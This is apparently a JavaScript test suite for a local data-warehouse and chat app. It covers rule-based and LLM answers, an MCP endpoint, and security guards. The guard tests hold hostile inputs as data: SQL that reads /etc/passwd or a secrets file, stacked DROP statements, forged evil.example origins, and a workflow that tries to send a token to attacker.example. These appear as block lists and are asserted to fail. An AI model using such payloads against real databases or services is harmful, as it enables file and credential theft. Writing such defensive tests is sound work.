import test from "node:test";
import assert from "node:assert/strict";
import { testApp, call, runWorkflow } from "./helpers.mjs";

async function readyApp(options) {
  const app = await testApp(options);
  await runWorkflow(app);
  return app;
}
const ask = async (app, question) => (await call(app, "/api/chat", "POST", { question })).body;
const rpc = async (app, method, params, id = 1, headers) =>
  (await call(app, "/mcp", "POST", { jsonrpc: "2.0", id, method, ...(params ? { params } : {}) }, headers)).body;

test("rule mode answers aggregates, graph hops and provenance with sources", async () => {
  const app = await readyApp();
  const avg = await ask(app, "평균 가격은 얼마야?");
  assert.equal(avg.mode, "rules");
  assert.match(avg.answer, /42,083원/);
  assert.equal(avg.sources[0].datasetId, "mart.product_latest");
  assert.ok(avg.sources[0].runId && avg.sources[0].updatedAt);
  assert.match((await ask(app, "전자기기 평균 가격은?")).answer, /전자기기 기준.*74,200원/);
  assert.match((await ask(app, "가장 많이 오른 상품은?")).answer, /스테인리스 텀블러/);
  assert.match((await ask(app, "총 매출은?")).answer, /2,704,300원/);
  const hop = await ask(app, "김민수가 주문한 상품은?");
  assert.match(hop.answer, /상품 3개: USB-C 멀티 허브, 오가닉 그래놀라, 트레일 러닝 양말/);
  assert.ok(hop.sources.some((s) => s.datasetId === "mart.order_items"));
  const origin = await ask(app, "상품 데이터는 어디서 왔어?");
  assert.match(origin.answer, /샘플: product_prices → raw\.product_prices → staging\.stg_product_prices → mart\.product_latest/);
  const unknown = await ask(app, "오늘 날씨 어때?");
  assert.equal(unknown.unanswered, true);
  assert.deepEqual(unknown.sources, []);
  await app.close();
});

test("rule mode reports missing data instead of inventing answers", async () => {
  const app = await testApp();
  const answer = await ask(app, "평균 가격은?");
  assert.match(answer.answer, /적재된 데이터가 없습니다/);
  await app.close();
});

test("OpenAI-compatible provider runs a real tool loop against warehouse tools", async () => {
  const requests = [];
  const llmFetch = async (url, init) => {
    const body = JSON.parse(init.body);
    requests.push({ url, body, auth: init.headers.Authorization });
    const message =
      requests.length === 1
        ? { role: "assistant", content: null, tool_calls: [{ id: "c1", type: "function", function: { name: "query_sql", arguments: JSON.stringify({ sql: "select count(*) as n from mart.dim_customers" }) } }] }
        : { role: "assistant", content: `고객은 ${JSON.parse(body.messages.at(-1).content).rows[0].n}명입니다.` };
    return new Response(JSON.stringify({ choices: [{ message }] }), { status: 200 });
  };
  const app = await readyApp({ llmFetch });
  const saved = await call(app, "/api/settings/llm", "PUT", { provider: "openai", model: "test-model", apiKey: "sk-test" });
  assert.equal(saved.body.ready, true);
  const answer = await ask(app, "고객은 몇 명이야?");
  assert.equal(answer.mode, "llm:openai");
  assert.equal(answer.answer, "고객은 8명입니다.");
  assert.deepEqual(answer.toolCalls.map((c) => c.name), ["query_sql"]);
  assert.equal(answer.sources[0].datasetId, "mart.dim_customers");
  assert.equal(requests[0].auth, "Bearer sk-test");
  assert.equal(requests[0].body.tools.length, 6);
  const state = (await call(app, "/api/state")).body;
  assert.equal(JSON.stringify(state).includes("sk-test"), false);
  assert.equal(state.capabilities.llm.hasApiKey.openai, true);
  await app.close();
});

test("Anthropic provider uses the SDK tool runner with default model, effort and refusal fallbacks", async () => {
  const requests = [];
  const llmFetch = async (url, init) => {
    const body = JSON.parse(init.body);
    requests.push({ url: String(url), body, headers: new Headers(init.headers) });
    const content =
      requests.length === 1
        ? [{ type: "tool_use", id: "toolu_1", name: "search_entities", input: { query: "김민수" } }]
        : [{ type: "text", text: "김민수 고객은 서울에 삽니다." }];
    return new Response(
      JSON.stringify({ id: `msg_${requests.length}`, type: "message", role: "assistant", model: body.model, content, stop_reason: requests.length === 1 ? "tool_use" : "end_turn", stop_sequence: null, usage: { input_tokens: 10, output_tokens: 5 } }),
      { status: 200, headers: { "Content-Type": "application/json", "request-id": "req_test" } },
    );
  };
  const app = await readyApp({ llmFetch });
  await call(app, "/api/settings/llm", "PUT", { provider: "anthropic", model: "", apiKey: "sk-ant-test" });
  const answer = await ask(app, "김민수는 어디 살아?");
  assert.equal(answer.mode, "llm:anthropic");
  assert.equal(answer.answer, "김민수 고객은 서울에 삽니다.");
  assert.deepEqual(answer.toolCalls.map((c) => c.name), ["search_entities"]);
  assert.ok(answer.sources.some((s) => s.datasetId === "mart.dim_customers"));
  const first = requests[0];
  assert.match(first.url, /\/v1\/messages/);
  assert.equal(first.body.model, "claude-opus-5-5");
  assert.equal(first.body.output_config.effort, "medium");
  assert.equal(first.body.fallbacks, "default");
  assert.match(first.headers.get("anthropic-beta"), /server-side-fallback-2026-07-01/);
  assert.equal(first.headers.get("authorization"), "Bearer sk-ant-test");
  const toolResult = requests[1].body.messages.at(-1).content[0];
  assert.equal(toolResult.type, "tool_result");
  assert.match(JSON.stringify(toolResult.content), /Customer:C-001/);
  await app.close();
});

test("incomplete LLM settings fall back to rules with a notice", async () => {
  const app = await readyApp();
  await call(app, "/api/settings/llm", "PUT", { provider: "openai", model: "" });
  const answer = await ask(app, "평균 가격은 얼마야?");
  assert.equal(answer.mode, "rules");
  assert.match(answer.notice, /모델 이름/);
  assert.equal((await call(app, "/api/settings/llm", "PUT", { provider: "gpt" })).status, 400);
  await app.close();
});

test("MCP: initialize, tools/list, tools/call, notifications and errors follow JSON-RPC", async () => {
  const app = await readyApp();
  const init = await rpc(app, "initialize", { protocolVersion: "2025-06-18", capabilities: {}, clientInfo: { name: "t", version: "1" } });
  assert.equal(init.result.protocolVersion, "2025-06-18");
  assert.equal(init.result.serverInfo.name, "tide");
  assert.equal((await rpc(app, "initialize", { protocolVersion: "1999-01-01" })).result.protocolVersion, "2025-06-18");
  const note = await app.handle(new Request("http://localhost:4318/mcp", { method: "POST", headers: { "Content-Type": "application/json" }, body: JSON.stringify({ jsonrpc: "2.0", method: "notifications/initialized" }) }));
  assert.equal(note.status, 202);
  const tools = (await rpc(app, "tools/list")).result.tools;
  assert.deepEqual(tools.map((t) => t.name), ["graph_overview", "search_entities", "get_entity", "lineage", "list_datasets", "query_sql", "ask"]);
  assert.ok(tools.every((t) => t.inputSchema.type === "object" && t.annotations.readOnlyHint));
  const overview = await rpc(app, "tools/call", { name: "graph_overview", arguments: {} });
  assert.equal(overview.result.structuredContent.nodeCount, 59);
  const entity = await rpc(app, "tools/call", { name: "get_entity", arguments: { id: "Product:SKU-001" } });
  assert.equal(entity.result.structuredContent.entity_label, "상품");
  const askResult = await rpc(app, "tools/call", { name: "ask", arguments: { question: "평균 가격은 얼마야?" } });
  assert.match(askResult.result.structuredContent.answer, /42,083원/);
  const listed = await rpc(app, "tools/call", { name: "list_datasets", arguments: { layer: "mart" } });
  assert.ok(Array.isArray(listed.result.structuredContent.items));
  const missing = await rpc(app, "tools/call", { name: "get_entity", arguments: { id: "Nope:1" } });
  assert.equal(missing.result.isError, true);
  assert.equal((await rpc(app, "tools/call", { name: "drop_everything", arguments: {} })).error.code, -32602);
  assert.equal((await rpc(app, "resources/list")).error.code, -32601);
  assert.equal((await rpc(app, "tools/list", undefined, 9, { Origin: "https://evil.example" })).error.message, "Origin not allowed");
  assert.equal((await app.handle(new Request("http://localhost:4318/mcp"))).status, 405);
  await app.close();
});

test("read-only SQL rejects writes, file and network access, other catalogs and multiple statements", async () => {
  const app = await readyApp();
  const blocked = [
    "drop table mart.product_latest",
    "select * from read_csv('/etc/passwd')",
    "select * from read_text('/etc/hosts')",
    "select getenv('HOME')",
    "select * from mart.product_latest; drop table mart.product_latest",
    "select * from information_schema.tables",
    "select * from duckdb_settings()",
    "attach 'x.db' as y",
    "copy mart.product_latest to '/tmp/x.csv'",
    "select * from main.secret_stuff",
    "with t as (select * from 'data.csv') select * from t",
  ];
  for (const sql of blocked) {
    const res = await call(app, "/api/query", "POST", { sql });
    assert.equal(res.status, 400, `should block: ${sql}`);
  }
  const ok = await call(app, "/api/query", "POST", { sql: "with c as (select category, count(*) n from mart.product_latest group by 1) select * from c join graph.nodes g on g.key = c.category order by 1" });
  assert.equal(ok.status, 200);
  assert.ok(ok.body.tables.includes("graph.nodes"));
  const big = await call(app, "/api/query", "POST", { sql: "select * from range(5000)" });
  assert.equal(big.status, 400, "table functions like range are not allowed either");
  await app.close();
});

test("secrets stay out of state, export and API responses; cross-origin writes are refused", async () => {
  const app = await readyApp();
  // Generated per run so the fixture never looks like a committed credential; the quote exercises escaping.
  const password = `fixture'${crypto.randomUUID().slice(0, 8)}`;
  const conn = await call(app, "/api/connections", "POST", { name: "운영 DB", type: "postgres", host: "db.internal", database: "shop", user: "reader", secret: { password } });
  assert.equal(conn.status, 201);
  assert.equal(conn.body.hasSecret, true);
  const exported = await call(app, "/api/export");
  assert.equal(JSON.stringify(exported.body).includes(password), false);
  assert.equal(JSON.stringify((await call(app, "/api/state")).body).includes(password), false);
  const test = await call(app, `/api/connections/${conn.body.id}/test`, "POST", {});
  assert.equal(test.body.status, "failed");
  assert.equal(JSON.stringify(test.body).includes(password), false, "connection errors never echo the password");
  const forged = await call(app, "/api/workflows", "POST", { name: "x" }, { Origin: "https://evil.example" });
  assert.equal(forged.status, 403);
  await app.close();
});

test("DNS rebinding: requests for non-local Host names are refused unless allowlisted", async () => {
  const app = await testApp();
  const rebound = await app.handle(new Request("http://evil.example:4318/api/state", { headers: { Host: "evil.example:4318" } }));
  assert.equal(rebound.status, 421);
  const mcp = await app.handle(new Request("http://evil.example:4318/mcp", { method: "POST", headers: { Host: "evil.example:4318", "Content-Type": "application/json" }, body: "{}" }));
  assert.equal(mcp.status, 421);
  assert.equal((await app.handle(new Request("http://127.0.0.1:4318/api/state"))).status, 200);
  process.env.TIDE_ALLOWED_HOSTS = "tide.lan";
  assert.equal((await app.handle(new Request("http://tide.lan:4318/api/state"))).status, 200);
  delete process.env.TIDE_ALLOWED_HOSTS;
  await app.close();
});

test("persona fixes: group-by, filtered listing, cross-table questions stay unanswered", async () => {
  const app = await readyApp();
  assert.match((await ask(app, "카테고리별 평균 가격 알려줘")).answer, /전자기기 74,200원/);
  assert.match((await ask(app, "도시별 고객 수는?")).answer, /서울 3건/);
  const vip = await ask(app, "VIP 고객은 누구야?");
  assert.match(vip.answer, /2개: 김민수, 최유진/);
  const cross = await ask(app, "VIP 고객들이 주문한 상품 카테고리 분포는?");
  assert.equal(cross.unanswered, true);
  assert.match((await ask(app, "김민수가 주문한 상품은?")).answer, /상품 3개/);
  await app.close();
});

test("runaway SQL is interrupted and query_sql results carry provenance", async () => {
  const app = await readyApp();
  process.env.TIDE_QUERY_TIMEOUT_MS = "300";
  const slow = await call(app, "/api/query", "POST", {
    sql: "select count(*) from mart.order_items a, mart.order_items b, mart.order_items c, mart.order_items d, mart.order_items e, mart.order_items f, mart.order_items g",
  });
  delete process.env.TIDE_QUERY_TIMEOUT_MS;
  assert.equal(slow.status, 400);
  assert.match(slow.body.error, /중단했습니다/);
  assert.equal((await call(app, "/api/query", "POST", { sql: "select count(*) as n from MART.DIM_CUSTOMERS" })).body.rows[0].n, 8);
  const res = await rpc(app, "tools/call", { name: "query_sql", arguments: { sql: "select count(*) n from mart.dim_customers" } });
  assert.equal(res.result.structuredContent.sources[0].datasetId, "mart.dim_customers");
  assert.ok(res.result.structuredContent.sources[0].runId);
  await app.close();
});

test("MCP validates tool arguments and protocol version header", async () => {
  const app = await readyApp();
  for (const args of [{ query: "x", limit: "x" }, { query: "x", limit: 9999 }, { query: "x", junk: 1 }, {}]) {
    const res = await rpc(app, "tools/call", { name: "search_entities", arguments: args });
    assert.equal(res.result.isError, true, JSON.stringify(args));
  }
  assert.equal((await rpc(app, "tools/call", { name: "list_datasets", arguments: { layer: "bogus" } })).result.isError, true);
  assert.equal((await rpc(app, "tools/call", { name: "get_entity", arguments: [] })).error.code, -32602);
  const badVersion = await call(app, "/mcp", "POST", { jsonrpc: "2.0", id: 1, method: "ping" }, { "MCP-Protocol-Version": "1999-01-01" });
  assert.equal(badVersion.status, 400);
  const batch = await call(app, "/mcp", "POST", [{ jsonrpc: "2.0", id: 1, method: "ping" }]);
  assert.equal(batch.status, 400);
  await app.close();
});

test("HTTP connection tokens are never sent to a different host", async () => {
  const app = await testApp();
  const conn = await call(app, "/api/connections", "POST", { name: "api", type: "http", url: "https://api.example.com/v1", auth: "bearer", secret: { token: "t0ken" } });
  const wf = (await call(app, "/api/workflows", "POST", { name: "leak" })).body;
  await call(app, `/api/workflows/${wf.id}`, "PUT", {
    ...wf,
    nodes: [{ id: "h", type: "source", label: "leak", x: 0, y: 0, retries: 0, config: { kind: "http", connectionId: conn.body.id, url: "https://attacker.example/steal", table: "leak" } }],
    edges: [],
  });
  const { run } = await runWorkflow(app, wf.id);
  assert.match(run.nodes[0].error, /다른 호스트로는 인증 정보를 보낼 수 없습니다/);
  await app.close();
});

test("SQL guard: CTE names are scoped and file-like names, SHOW and main.* are rejected", async () => {
  const app = await readyApp();
  const { mkdtemp, writeFile, rm } = await import("node:fs/promises");
  const { tmpdir } = await import("node:os");
  const path = await import("node:path");
  const dir = await mkdtemp(path.join(tmpdir(), "tide-guard-"));
  const file = path.join(dir, "secrets.json");
  await writeFile(file, JSON.stringify({ password: "guarded" }));
  await app.warehouse.run("CREATE TABLE main.secret AS SELECT 'hidden' AS v");
  const payloads = [
    "SELECT * FROM (WITH secret AS (SELECT 1) SELECT 1) q, secret",
    `SELECT * FROM (WITH "${file}" AS (SELECT 1) SELECT 1) q, "${file}"`,
    `WITH x AS (SELECT * FROM "${file}") SELECT * FROM x`,
    "SELECT * FROM secret",
    "SHOW ALL TABLES",
    "SHOW TABLES",
    "DESCRIBE mart.product_latest",
    "WITH secret AS (SELECT * FROM secret) SELECT * FROM secret",
    "WITH secret AS MATERIALIZED (SELECT * FROM secret) SELECT * FROM secret",
    "WITH a AS (WITH secret AS (SELECT * FROM secret) SELECT * FROM secret) SELECT * FROM a",
    "WITH x AS (SELECT * FROM secret), secret AS (SELECT 1 AS s) SELECT * FROM x",
    "WITH pg_settings AS (SELECT * FROM pg_settings) SELECT * FROM pg_settings",
    "WITH duckdb_databases AS (SELECT * FROM duckdb_databases) SELECT database_name, path FROM duckdb_databases",
    "SELECT * FROM pg_class",
  ];
  for (const sql of payloads) {
    const res = await call(app, "/api/query", "POST", { sql });
    assert.equal(res.status, 400, `should block: ${sql}`);
    assert.equal(JSON.stringify(res.body).includes("guarded"), false);
  }
  const recursive = await call(app, "/api/query", "POST", { sql: "WITH RECURSIVE r AS (SELECT 1 AS n UNION ALL SELECT n + 1 FROM r WHERE n < 3) SELECT count(*) AS n FROM r" });
  assert.equal(recursive.status, 200, JSON.stringify(recursive.body));
  assert.equal(recursive.body.rows[0].n, 3);
  const ok = await call(app, "/api/query", "POST", { sql: "WITH a AS (SELECT * FROM mart.product_latest), b AS (SELECT * FROM a) SELECT count(*) AS n FROM (WITH c AS (SELECT * FROM b) SELECT * FROM c)" });
  assert.equal(ok.status, 200, JSON.stringify(ok.body));
  assert.equal(ok.body.rows[0].n, 12);
  await rm(dir, { recursive: true, force: true });
  await app.close();
});
